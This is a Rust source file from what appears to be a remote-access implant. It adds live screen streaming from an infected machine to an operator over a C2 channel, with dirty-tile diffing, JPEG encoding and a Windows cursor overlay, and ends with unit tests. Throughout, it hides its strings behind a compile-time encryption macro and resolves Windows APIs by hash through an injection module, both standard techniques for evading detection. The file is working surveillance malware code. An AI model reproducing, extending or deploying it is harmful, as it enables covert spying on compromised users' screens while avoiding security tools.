// src/agent/stream.rs
//
// Live screen streaming for the agent. One capture thread per stream
// grabs desktop frames, diffs them into dirty tiles, JPEG-encodes the
// changes and ships them upstream as wire messages on the C2 channel.
//
// Capture primitive: the `screenshots` crate (GDI on Windows, X11 on
// Linux) - the same path the one-shot screenshot command uses. On
// Windows the mouse cursor is drawn into the frame before diffing
// (BitBlt/GetDIBits-style captures omit it, and interactive viewing is
// unusable without it). musl builds have no X11/GDI capture linked in;
// stream:start returns a clear error there (same stub pattern as
// scripting/media.rs).
//
// Scheduler: emit at most `fps` frames; skip frames with no dirty tiles;
// force a full frame every HEARTBEAT so late-joining viewers sync up.
//
// Wire protocol (inside CommandResponse.output, intercepted server-side):
// full frame: STREAM_FRAME|<id>|<seq>|<w>|<h>|<b64 jpeg>
// delta: STREAM_DELTA|<id>|<seq>|<tile>|x,y,<b64>[;x,y,<b64>...]
// end notice: STREAM_END|<id>|<reason>
//
// Commands (handlers/interactive.rs):
// stream:start <id> <fps> <quality> <monitor|->
// stream:stop <id|all>
// stream:list

use std::collections::HashMap;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::Duration;

use base64::{Engine as _, engine::general_purpose::STANDARD as BASE64};
use tokio::sync::mpsc;

use crate::agent::pty::send_wire;
use crate::strcrypt_rt;
use strcrypt::aes_str;

// ── Tunables ───────────────────────────────────────────────────────────

/// Dirty-tile edge length in pixels.
const TILE_SIZE: u32 = 64;
/// Full-frame heartbeat: even an idle desktop re-syncs viewers this often.
const HEARTBEAT: Duration = Duration::from_secs(5);
/// Cap on concurrent streams per agent.
const MAX_STREAMS: usize = 4;
/// Base64 budget per STREAM_DELTA message; bigger batches are split.
const MAX_DELTA_BATCH_B64: usize = 900_000;

// ── Config + argument parsing (pure) ───────────────────────────────────

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct StreamConfig {
    pub fps: u32,
    pub quality: u8,
    pub monitor: Option<u32>,
}

pub fn frame_interval(fps: u32) -> Duration {
    Duration::from_millis(1000 / fps.clamp(1, 60) as u64)
}

/// Stream ids share the PTY id rules (pipe-delimited wire safety).
pub fn valid_stream_id(id: &str) -> bool {
    !id.is_empty() && id.len() <= 64
        && id.chars().all(|c| c.is_ascii_alphanumeric() || c == '-')
}

/// Parse `stream:start` arguments: `<id> <fps> <quality> <monitor|->`.
pub fn parse_start_args(args: &str) -> Result<(String, StreamConfig), String> {
    let parts: Vec<&str> = args.split_whitespace().collect();
    if parts.len() < 4 {
        return Err(aes_str!("Usage: stream:start <id> <fps> <quality> <monitor|->"));
    }
    if !valid_stream_id(parts[0]) {
        return Err(aes_str!("invalid stream id"));
    }
    let fps = parts[1].parse::<u32>().map_err(|_| aes_str!("invalid fps"))?.clamp(1, 60);
    let quality = parts[2].parse::<u8>().map_err(|_| aes_str!("invalid quality"))?.clamp(1, 100);
    let monitor = match parts[3] {
        "-" => None,
        s => Some(s.parse::<u32>().map_err(|_| aes_str!("invalid monitor index"))?),
    };
    Ok((parts[0].to_string(), StreamConfig { fps, quality, monitor }))
}

// ── Wire message builders (pure) ───────────────────────────────────────

pub fn wire_stream_frame(id: &str, seq: u64, w: u32, h: u32, jpeg_b64: &str) -> String {
    format!("{}|{}|{}|{}|{}|{}", aes_str!("STREAM_FRAME"), id, seq, w, h, jpeg_b64)
}

pub fn wire_stream_delta(id: &str, seq: u64, tile: u32, tiles: &[(u32, u32, String)]) -> String {
    // b64 contains neither ',' nor ';', so the tile fields stay tight.
    let body = tiles.iter()
        .map(|(x, y, b64)| format!("{},{},{}", x, y, b64))
        .collect::<Vec<_>>()
        .join(";");
    format!("{}|{}|{}|{}|{}", aes_str!("STREAM_DELTA"), id, seq, tile, body)
}

pub fn wire_stream_end(id: &str, reason: &str) -> String {
    format!("{}|{}|{}", aes_str!("STREAM_END"), id, reason)
}

// ── Dirty-tile differ (pure) ───────────────────────────────────────────

/// Result of diffing one captured frame against the previous one.
#[derive(Debug, PartialEq, Eq)]
pub enum Diff {
    /// First frame or a dimension change: send the whole frame.
    Full,
    /// Only these tile top-left coordinates changed since last frame.
    Tiles(Vec<(u32, u32)>),
    /// Nothing changed.
    Clean,
}

pub struct TileDiffer {
    tile: u32,
    prev_w: u32,
    prev_h: u32,
    hashes: Vec<u64>,
    primed: bool,
}

/// FNV-1a 64 over one tile's RGBA bytes (handles ragged right/bottom
/// edges by clamping to the frame).
fn tile_hash(rgba: &[u8], w: u32, h: u32, tile: u32, x: u32, y: u32) -> u64 {
    let mut hash: u64 = 0xcbf2_9ce4_8422_2325;
    let stride = w as usize * 4;
    let x_end = (x + tile).min(w);
    let y_end = (y + tile).min(h);
    for row in y..y_end {
        let start = row as usize * stride + x as usize * 4;
        let end = row as usize * stride + x_end as usize * 4;
        for &b in &rgba[start..end] {
            hash ^= b as u64;
            hash = hash.wrapping_mul(0x0000_0100_0000_01b3);
        }
    }
    hash
}

impl TileDiffer {
    pub fn new(tile: u32) -> Self {
        Self { tile, prev_w: 0, prev_h: 0, hashes: Vec::new(), primed: false }
    }

    pub fn diff(&mut self, w: u32, h: u32, rgba: &[u8]) -> Diff {
        if rgba.len() != (w as usize) * (h as usize) * 4 || w == 0 || h == 0 {
            // Degenerate frame: refuse rather than diff garbage.
            return Diff::Clean;
        }
        let cols = w.div_ceil(self.tile);
        let rows = h.div_ceil(self.tile);
        let count = (cols * rows) as usize;

        if !self.primed || self.prev_w != w || self.prev_h != h || self.hashes.len() != count {
            self.hashes.clear();
            for ty in 0..rows {
                for tx in 0..cols {
                    let hash = tile_hash(rgba, w, h, self.tile, tx * self.tile, ty * self.tile);
                    self.hashes.push(hash);
                }
            }
            self.prev_w = w;
            self.prev_h = h;
            self.primed = true;
            return Diff::Full;
        }

        let mut dirty = Vec::new();
        for ty in 0..rows {
            for tx in 0..cols {
                let idx = (ty * cols + tx) as usize;
                let hash = tile_hash(rgba, w, h, self.tile, tx * self.tile, ty * self.tile);
                if self.hashes[idx] != hash {
                    self.hashes[idx] = hash;
                    dirty.push((tx * self.tile, ty * self.tile));
                }
            }
        }
        if dirty.is_empty() { Diff::Clean } else { Diff::Tiles(dirty) }
    }
}

/// Copy one tile's RGBA bytes out of a frame (edge tiles are smaller).
pub fn tile_rgba(rgba: &[u8], w: u32, h: u32, tile: u32, x: u32, y: u32) -> (u32, u32, Vec<u8>) {
    let tw = tile.min(w.saturating_sub(x));
    let th = tile.min(h.saturating_sub(y));
    let stride = w as usize * 4;
    let mut out = Vec::with_capacity((tw * th) as usize * 4);
    for row in y..(y + th) {
        let start = row as usize * stride + x as usize * 4;
        out.extend_from_slice(&rgba[start..start + tw as usize * 4]);
    }
    (tw, th, out)
}

// ── Frame scheduler (pure) ─────────────────────────────────────────────

#[derive(Debug, PartialEq, Eq)]
pub enum Emit {
    Skip,
    Delta,
    Full,
}

/// Decide what (if anything) to send for one captured frame.
/// - Full when the differ reset (first frame / resolution change).
/// - Delta when tiles changed.
/// - Full heartbeat when nothing has been sent for HEARTBEAT, so viewers
/// that joined mid-stream (broadcast channels deliver no backlog) get a
/// baseline without operator action.
/// - Skip otherwise: an idle desktop must not burn bandwidth.
pub fn decide_emit(diff: &Diff, since_last_emit: Duration) -> Emit {
    match diff {
        Diff::Full => Emit::Full,
        Diff::Tiles(_) => Emit::Delta,
        Diff::Clean => {
            if since_last_emit >= HEARTBEAT { Emit::Full } else { Emit::Skip }
        }
    }
}

// ── Stream manager ─────────────────────────────────────────────────────

#[derive(Clone, Debug)]
pub struct StreamMeta {
    pub id: String,
    pub fps: u32,
    pub quality: u8,
    pub monitor: Option<u32>,
    pub started_at: String,
}

pub struct StreamHandle {
    pub meta: StreamMeta,
    stop: Arc<AtomicBool>,
}

pub struct StreamManager {
    streams: HashMap<String, StreamHandle>,
}

impl StreamManager {
    fn new() -> Self {
        Self { streams: HashMap::new() }
    }

    pub fn start(
        &mut self,
        id: &str,
        cfg: StreamConfig,
        tx: mpsc::Sender<Vec<u8>>,
        req_id: u64,
    ) -> Result<StreamMeta, String> {
        if !valid_stream_id(id) {
            return Err(aes_str!("invalid stream id"));
        }
        if self.streams.contains_key(id) {
            return Err(aes_str!("stream id already in use"));
        }
        if self.streams.len() >= MAX_STREAMS {
            return Err(aes_str!("stream limit reached"));
        }
        let stop = Arc::new(AtomicBool::new(false));
        let meta = StreamMeta {
            id: id.to_string(),
            fps: cfg.fps,
            quality: cfg.quality,
            monitor: cfg.monitor,
            started_at: chrono::Utc::now().to_rfc3339(),
        };
        capture::spawn(id.to_string(), cfg, stop.clone(), tx, req_id)?;
        self.streams.insert(id.to_string(), StreamHandle { meta: meta.clone(), stop });
        Ok(meta)
    }

    /// Returns a human-readable result. "all" stops every stream.
    pub fn stop(&mut self, id: &str) -> Result<String, String> {
        if id == "all" {
            let n = self.streams.len();
            for (_, h) in self.streams.drain() {
                h.stop.store(true, Ordering::Relaxed);
            }
            return Ok(format!("{} {} {}", aes_str!("stopped"), n, aes_str!("stream(s)")));
        }
        match self.streams.remove(id) {
            Some(h) => {
                h.stop.store(true, Ordering::Relaxed);
                Ok(format!("{} {}", aes_str!("stream stopped:"), id))
            }
            None => Err(aes_str!("unknown stream id")),
        }
    }

    /// The capture thread calls this when it ends on its own (capture
    /// failure). Idempotent: stop() may already have removed the entry.
    pub fn note_end(&mut self, id: &str) {
        self.streams.remove(id);
    }

    pub fn list(&self) -> Vec<StreamMeta> {
        self.streams.values().map(|h| h.meta.clone()).collect()
    }
}

pub fn manager() -> &'static Mutex<StreamManager> {
    static MGR: OnceLock<Mutex<StreamManager>> = OnceLock::new();
    MGR.get_or_init(|| Mutex::new(StreamManager::new()))
}

pub fn manager_note_end(id: &str) {
    if let Ok(mut m) = manager().lock() {
        m.note_end(id);
    }
}

// ── JPEG encoding (not musl: follows the screenshot cfg gate) ──────────

#[cfg(not(target_env = "musl"))]
fn encode_jpeg(w: u32, h: u32, rgba: &[u8], quality: u8) -> Result<Vec<u8>, String> {
    use image::ImageOutputFormat;
    let img = image::RgbaImage::from_raw(w, h, rgba.to_vec())
        .ok_or_else(|| aes_str!("frame buffer size mismatch"))?;
    // JPEG has no alpha: convert to RGB explicitly.
    let rgb = image::DynamicImage::ImageRgba8(img).to_rgb8();
    let mut cursor = std::io::Cursor::new(Vec::new());
    rgb.write_to(&mut cursor, ImageOutputFormat::Jpeg(quality))
        .map_err(|e| format!("{}{}", aes_str!("jpeg encode: "), e))?;
    Ok(cursor.into_inner())
}

// ── Capture engine ─────────────────────────────────────────────────────

#[cfg(not(target_env = "musl"))]
mod capture {
    use super::*;
    use std::time::Instant;

    pub fn spawn(
        id: String,
        cfg: StreamConfig,
        stop: Arc<AtomicBool>,
        tx: mpsc::Sender<Vec<u8>>,
        req_id: u64,
    ) -> Result<(), String> {
        std::thread::Builder::new()
            .name(format!("{}{}", aes_str!("rcm-stream-"), id))
            .spawn(move || run_stream(id, cfg, stop, tx, req_id))
            .map_err(|e| format!("{}{}", aes_str!("stream thread spawn: "), e))?;
        Ok(())
    }

    /// Grab one frame from the selected monitor. `screens` is cached
    /// across frames (monitor enumeration is expensive) and refreshed on
    /// capture failure. Returns (w, h, RGBA bytes).
    fn capture_frame(
        screens: &mut Vec<screenshots::Screen>,
        monitor: Option<u32>,
    ) -> Result<(u32, u32, Vec<u8>), String> {
        fn once(
            screens: &[screenshots::Screen],
            monitor: Option<u32>,
        ) -> Result<(u32, u32, Vec<u8>, i32, i32), String> {
            let idx = monitor.unwrap_or(0) as usize;
            let screen = screens.get(idx)
                .ok_or_else(|| aes_str!("no such monitor"))?;
            let img = screen.capture()
                .map_err(|e| format!("{}{}", aes_str!("capture: "), e))?;
            let (w, h) = (img.width(), img.height());
            let origin = (screen.display_info.x, screen.display_info.y);
            let raw = img.into_raw();
            // Windows: draw the cursor into the frame before diffing.
            #[cfg(target_os = "windows")]
            let raw = {
                let mut raw = raw;
                super::cursor::overlay(&mut raw, w, h, origin.0, origin.1);
                raw
            };
            Ok((w, h, raw, origin.0, origin.1))
        }
        match once(screens, monitor) {
            Ok((w, h, raw, _, _)) => Ok((w, h, raw)),
            Err(_first) => {
                // Refresh the monitor cache once and retry: display
                // topology changes otherwise wedge the stream.
                *screens = screenshots::Screen::all()
                    .map_err(|e| format!("{}{}", aes_str!("monitor enum: "), e))?;
                once(screens, monitor).map(|(w, h, raw, _, _)| (w, h, raw))
                    .map_err(|_| super::aes_capture_err())
            }
        }
    }

    fn run_stream(
        id: String,
        cfg: StreamConfig,
        stop: Arc<AtomicBool>,
        tx: mpsc::Sender<Vec<u8>>,
        req_id: u64,
    ) {
        let mut differ = TileDiffer::new(TILE_SIZE);
        let interval = frame_interval(cfg.fps);
        let mut last_emit = Instant::now() - HEARTBEAT;
        let mut seq: u64 = 0;
        let mut screens = match screenshots::Screen::all() {
            Ok(s) => s,
            Err(e) => {
                send_wire(&tx, req_id, wire_stream_end(&id,
                    &format!("{}{}", aes_str!("monitor enum: "), e)));
                manager_note_end(&id);
                return;
            }
        };

        loop {
            if stop.load(Ordering::Relaxed) {
                break;
            }
            let frame_start = Instant::now();
            match capture_frame(&mut screens, cfg.monitor) {
                Err(e) => {
                    // Terminal: report the real error and end here. The
                    // unconditional tail send below is only for the
                    // operator-stop path; falling through would emit a
                    // second STREAM_END that overwrites the true reason.
                    send_wire(&tx, req_id, wire_stream_end(&id, &e));
                    manager_note_end(&id);
                    return;
                }
                Ok((w, h, rgba)) => {
                    let diff = differ.diff(w, h, &rgba);
                    match decide_emit(&diff, last_emit.elapsed()) {
                        Emit::Skip => {}
                        Emit::Full => {
                            if let Ok(jpg) = encode_jpeg(w, h, &rgba, cfg.quality) {
                                seq += 1;
                                send_wire(&tx, req_id,
                                    wire_stream_frame(&id, seq, w, h, &BASE64.encode(&jpg)));
                                last_emit = Instant::now();
                            }
                        }
                        Emit::Delta => {
                            if let Diff::Tiles(tiles) = diff {
                                seq += 1;
                                send_delta(&id, seq, &tiles, &rgba, w, h, cfg.quality, &tx, req_id);
                                last_emit = Instant::now();
                            }
                        }
                    }
                }
            }
            let spent = frame_start.elapsed();
            if spent < interval {
                std::thread::sleep(interval - spent);
            }
        }

        send_wire(&tx, req_id, wire_stream_end(&id, &aes_str!("stopped")));
        manager_note_end(&id);
    }

    /// JPEG-encode dirty tiles and ship them in size-bounded batches.
    fn send_delta(
        id: &str,
        seq: u64,
        tiles: &[(u32, u32)],
        rgba: &[u8],
        w: u32,
        h: u32,
        quality: u8,
        tx: &mpsc::Sender<Vec<u8>>,
        req_id: u64,
    ) {
        let mut batch: Vec<(u32, u32, String)> = Vec::new();
        let mut batch_b64 = 0usize;
        for &(x, y) in tiles {
            let (tw, th, raw) = tile_rgba(rgba, w, h, TILE_SIZE, x, y);
            if let Ok(jpg) = encode_jpeg(tw, th, &raw, quality) {
                let b64 = BASE64.encode(&jpg);
                batch_b64 += b64.len();
                batch.push((x, y, b64));
                if batch_b64 >= MAX_DELTA_BATCH_B64 {
                    send_wire(tx, req_id, wire_stream_delta(id, seq, TILE_SIZE, &batch));
                    batch.clear();
                    batch_b64 = 0;
                }
            }
        }
        if !batch.is_empty() {
            send_wire(tx, req_id, wire_stream_delta(id, seq, TILE_SIZE, &batch));
        }
    }
}

#[cfg(not(target_env = "musl"))]
fn aes_capture_err() -> String {
    aes_str!("capture failed (monitor cache refreshed)")
}

/// musl builds link no X11/GDI capture (same constraint as the one-shot
/// screenshot path in scripting/media.rs): start fails with a clear
/// error instead of spawning a thread that can only fail.
#[cfg(target_env = "musl")]
mod capture {
    use super::*;

    pub fn spawn(
        _id: String,
        _cfg: StreamConfig,
        _stop: Arc<AtomicBool>,
        _tx: mpsc::Sender<Vec<u8>>,
        _req_id: u64,
    ) -> Result<(), String> {
        Err(aes_str!("screen streaming unavailable on this build (static musl: no X11/GDI capture)"))
    }
}

// ── Cursor overlay (Windows) ───────────────────────────────────────────
// BitBlt/GetDIBits captures omit the pointer; draw it into the frame
// buffer so the operator can see where input will land. Best effort:
// any failure leaves the frame cursorless rather than failing capture.

#[cfg(all(target_os = "windows", not(target_env = "musl")))]
pub mod cursor {
    use std::ffi::c_void;
    use std::sync::OnceLock;

    use crate::agent::injection::win_resolve::{resolve_ptr, fnv1a_32};

    const CURSOR_SHOWING: u32 = 0x0000_0001;
    const DI_NORMAL: u32 = 0x0003;
    const DIB_RGB_COLORS: u32 = 0;
    const BI_RGB: u32 = 0;

    type Handle = *mut c_void;

    #[repr(C)]
    #[derive(Copy, Clone)]
    struct Point { x: i32, y: i32 }

    #[repr(C)]
    struct CursorInfo {
        cb_size: u32,
        flags: u32,
        h_cursor: Handle,
        pt_screen_pos: Point,
    }

    #[repr(C)]
    struct BitmapInfoHeader {
        bi_size: u32,
        bi_width: i32,
        bi_height: i32,
        bi_planes: u16,
        bi_bit_count: u16,
        bi_compression: u32,
        bi_size_image: u32,
        bi_x_pels_per_meter: i32,
        bi_y_pels_per_meter: i32,
        bi_clr_used: u32,
        bi_clr_important: u32,
    }

    #[repr(C)]
    struct BitmapInfo {
        bmi_header: BitmapInfoHeader,
        bmi_colors: [u32; 1],
    }

    macro_rules! lazy_api {
        ($fn_name:ident, $dll:literal, $export:literal, $ty:ty) => {
            unsafe fn $fn_name() -> Option<$ty> {
                static P: OnceLock<usize> = OnceLock::new();
                let p = *P.get_or_init(|| resolve_ptr($dll, fnv1a_32($export)));
                if p == 0 { None } else { Some(std::mem::transmute::<usize, $ty>(p)) }
            }
        };
    }

    type FnGetCursorInfo = unsafe extern "system" fn(*mut CursorInfo) -> i32;
    type FnDrawIconEx = unsafe extern "system" fn(Handle, i32, i32, Handle, i32, i32, u32, Handle, u32) -> i32;
    type FnCreateCompatibleDC = unsafe extern "system" fn(Handle) -> Handle;
    type FnCreateDIBSection = unsafe extern "system" fn(Handle, *const BitmapInfo, u32, *mut *mut c_void, Handle, u32) -> Handle;
    type FnSelectObject = unsafe extern "system" fn(Handle, Handle) -> Handle;
    type FnDeleteObject = unsafe extern "system" fn(Handle) -> i32;
    type FnDeleteDC = unsafe extern "system" fn(Handle) -> i32;

    lazy_api!(get_cursor_info, b"user32.dll\0", b"GetCursorInfo", FnGetCursorInfo);
    lazy_api!(draw_icon_ex, b"user32.dll\0", b"DrawIconEx", FnDrawIconEx);
    lazy_api!(create_compatible_dc, b"gdi32.dll\0", b"CreateCompatibleDC", FnCreateCompatibleDC);
    lazy_api!(create_dib_section, b"gdi32.dll\0", b"CreateDIBSection", FnCreateDIBSection);
    lazy_api!(select_object, b"gdi32.dll\0", b"SelectObject", FnSelectObject);
    lazy_api!(delete_object, b"gdi32.dll\0", b"DeleteObject", FnDeleteObject);
    lazy_api!(delete_dc, b"gdi32.dll\0", b"DeleteDC", FnDeleteDC);

    /// Draw the current pointer into `rgba` (origin = monitor offset in
    /// virtual-screen coordinates). Silently no-ops on any failure.
    pub fn overlay(rgba: &mut [u8], w: u32, h: u32, origin_x: i32, origin_y: i32) {
        unsafe {
            let Some(f_get) = get_cursor_info() else { return };
            let Some(f_draw) = draw_icon_ex() else { return };
            let Some(f_mkdc) = create_compatible_dc() else { return };
            let Some(f_dib) = create_dib_section() else { return };
            let Some(f_sel) = select_object() else { return };

            let mut ci: CursorInfo = std::mem::zeroed();
            ci.cb_size = std::mem::size_of::<CursorInfo>() as u32;
            if f_get(&mut ci) == 0 || ci.flags & CURSOR_SHOWING == 0 || ci.h_cursor.is_null() {
                return;
            }
            let cx = ci.pt_screen_pos.x - origin_x;
            let cy = ci.pt_screen_pos.y - origin_y;
            if cx < -64 || cy < -64 || cx >= w as i32 + 64 || cy >= h as i32 + 64 {
                return; // pointer not on this monitor
            }

            let dc = f_mkdc(std::ptr::null_mut());
            if dc.is_null() { return; }
            let mut bmi: BitmapInfo = std::mem::zeroed();
            bmi.bmi_header = BitmapInfoHeader {
                bi_size: std::mem::size_of::<BitmapInfoHeader>() as u32,
                bi_width: w as i32,
                bi_height: -(h as i32), // top-down rows match our buffer
                bi_planes: 1,
                bi_bit_count: 32,
                bi_compression: BI_RGB,
                bi_size_image: 0,
                bi_x_pels_per_meter: 0,
                bi_y_pels_per_meter: 0,
                bi_clr_used: 0,
                bi_clr_important: 0,
            };
            let mut bits: *mut c_void = std::ptr::null_mut();
            let bmp = f_dib(dc, &bmi, DIB_RGB_COLORS, &mut bits, std::ptr::null_mut(), 0);
            if bmp.is_null() || bits.is_null() {
                if let Some(f) = delete_dc() { f(dc); }
                return;
            }
            let old = f_sel(dc, bmp);

            // Upload the frame as BGRA, draw, download as RGBA.
            let len = (w as usize) * (h as usize) * 4;
            let dst = std::slice::from_raw_parts_mut(bits as *mut u8, len);
            for (d, s) in dst.chunks_exact_mut(4).zip(rgba.chunks_exact(4)) {
                d[0] = s[2];
                d[1] = s[1];
                d[2] = s[0];
                d[3] = 0xFF;
            }
            f_draw(dc, cx, cy, ci.h_cursor, 0, 0, 0, std::ptr::null_mut(), DI_NORMAL);
            for (d, s) in rgba.chunks_exact_mut(4).zip(dst.chunks_exact(4)) {
                d[0] = s[2];
                d[1] = s[1];
                d[2] = s[0];
            }

            f_sel(dc, old);
            if let Some(f) = delete_object() { f(bmp); }
            if let Some(f) = delete_dc() { f(dc); }
        }
    }
}

// ── Tests ──────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;

    fn frame(w: u32, h: u32, fill: u8) -> Vec<u8> {
        vec![fill; (w * h * 4) as usize]
    }

    // ── argument parsing ───────────────────────────────────────────────

    #[test]
    fn start_args_parse_and_clamp() {
        let (id, cfg) = parse_start_args("s1 10 70 -").unwrap();
        assert_eq!(id, "s1");
        assert_eq!(cfg, StreamConfig { fps: 10, quality: 70, monitor: None });
        let (_, cfg) = parse_start_args("s1 0 200 2").unwrap();
        assert_eq!(cfg, StreamConfig { fps: 1, quality: 100, monitor: Some(2) });
        assert!(parse_start_args("s1 10 70").is_err());
        assert!(parse_start_args("bad|id 10 70 -").is_err());
        assert!(parse_start_args("s1 xx 70 -").is_err());
        assert!(parse_start_args("s1 10 70 nope").is_err());
    }

    #[test]
    fn stream_id_rules() {
        assert!(valid_stream_id("a-b1"));
        assert!(!valid_stream_id(""));
        assert!(!valid_stream_id("a b"));
        assert!(!valid_stream_id("a|b"));
    }

    #[test]
    fn frame_interval_bounds() {
        assert_eq!(frame_interval(10), Duration::from_millis(100));
        assert_eq!(frame_interval(0), Duration::from_millis(1000));
        assert_eq!(frame_interval(1000), Duration::from_millis(16));
    }

    // ── wire messages ──────────────────────────────────────────────────

    #[test]
    fn wire_message_shapes() {
        assert_eq!(wire_stream_frame("s1", 3, 1920, 1080, "QUJD"),
            "STREAM_FRAME|s1|3|1920|1080|QUJD");
        let tiles = vec![(0u32, 0u32, "AA".to_string()), (64u32, 128u32, "BB".to_string())];
        assert_eq!(wire_stream_delta("s1", 4, 64, &tiles),
            "STREAM_DELTA|s1|4|64|0,0,AA;64,128,BB");
        assert_eq!(wire_stream_end("s1", "stopped"), "STREAM_END|s1|stopped");
    }

    // ── dirty-tile differ ──────────────────────────────────────────────

    #[test]
    fn first_frame_is_full() {
        let mut d = TileDiffer::new(64);
        assert_eq!(d.diff(128, 128, &frame(128, 128, 0)), Diff::Full);
    }

    #[test]
    fn unchanged_frame_is_clean() {
        let mut d = TileDiffer::new(64);
        let f = frame(128, 128, 7);
        assert_eq!(d.diff(128, 128, &f), Diff::Full);
        assert_eq!(d.diff(128, 128, &f), Diff::Clean);
    }

    #[test]
    fn single_pixel_change_marks_one_tile() {
        let mut d = TileDiffer::new(64);
        let mut f = frame(128, 128, 0);
        assert_eq!(d.diff(128, 128, &f), Diff::Full);
        // Flip one pixel inside tile (1, 0) -> top-left (64, 0).
        let idx = (10 * 128 + 70) as usize * 4;
        f[idx] = 255;
        assert_eq!(d.diff(128, 128, &f), Diff::Tiles(vec![(64, 0)]));
        // Same frame again: clean (hash cache updated).
        assert_eq!(d.diff(128, 128, &f), Diff::Clean);
    }

    #[test]
    fn resolution_change_forces_full() {
        let mut d = TileDiffer::new(64);
        assert_eq!(d.diff(128, 128, &frame(128, 128, 0)), Diff::Full);
        assert_eq!(d.diff(256, 128, &frame(256, 128, 0)), Diff::Full);
    }

    #[test]
    fn ragged_edge_frames_diff() {
        // 100x50: not a multiple of the 64px tile -> ragged edges.
        let mut d = TileDiffer::new(64);
        let mut f = frame(100, 50, 3);
        assert_eq!(d.diff(100, 50, &f), Diff::Full);
        assert_eq!(d.diff(100, 50, &f), Diff::Clean);
        f[(49 * 100 + 99) as usize * 4] = 9; // bottom-right corner pixel
        assert_eq!(d.diff(100, 50, &f), Diff::Tiles(vec![(64, 0)]));
    }

    #[test]
    fn degenerate_frame_is_clean_not_panic() {
        let mut d = TileDiffer::new(64);
        assert_eq!(d.diff(0, 0, &[]), Diff::Clean);
        assert_eq!(d.diff(10, 10, &[0u8; 4]), Diff::Clean);
    }

    #[test]
    fn tile_rgba_extracts_edges() {
        let f = frame(100, 50, 1);
        let (tw, th, bytes) = tile_rgba(&f, 100, 50, 64, 64, 0);
        assert_eq!((tw, th), (36, 50));
        assert_eq!(bytes.len(), (36 * 50 * 4) as usize);
        let (tw, th, bytes) = tile_rgba(&f, 100, 50, 64, 0, 0);
        assert_eq!((tw, th), (64, 50));
        assert_eq!(bytes.len(), (64 * 50 * 4) as usize);
    }

    // ── scheduler / coalescing ─────────────────────────────────────────

    #[test]
    fn emit_decision_matrix() {
        assert_eq!(decide_emit(&Diff::Full, Duration::ZERO), Emit::Full);
        assert_eq!(decide_emit(&Diff::Tiles(vec![(0, 0)]), Duration::ZERO), Emit::Delta);
        assert_eq!(decide_emit(&Diff::Clean, Duration::from_secs(1)), Emit::Skip);
        assert_eq!(decide_emit(&Diff::Clean, HEARTBEAT), Emit::Full);
        assert_eq!(decide_emit(&Diff::Clean, HEARTBEAT + Duration::from_secs(1)), Emit::Full);
    }

    // ── manager bookkeeping ────────────────────────────────────────────

    #[test]
    fn manager_id_validation_and_stop_all() {
        let mut m = StreamManager::new();
        let (tx, _rx) = mpsc::channel(1);
        assert!(m.start("bad id", StreamConfig { fps: 5, quality: 60, monitor: None }, tx.clone(), 1).is_err());
        assert!(m.stop("missing").is_err());
        // stop all on an empty manager is a clean no-op.
        assert!(m.stop("all").unwrap().contains('0'));
    }

    #[test]
    fn note_end_is_idempotent() {
        let mut m = StreamManager::new();
        m.note_end("ghost");
        m.note_end("ghost");
    }
}
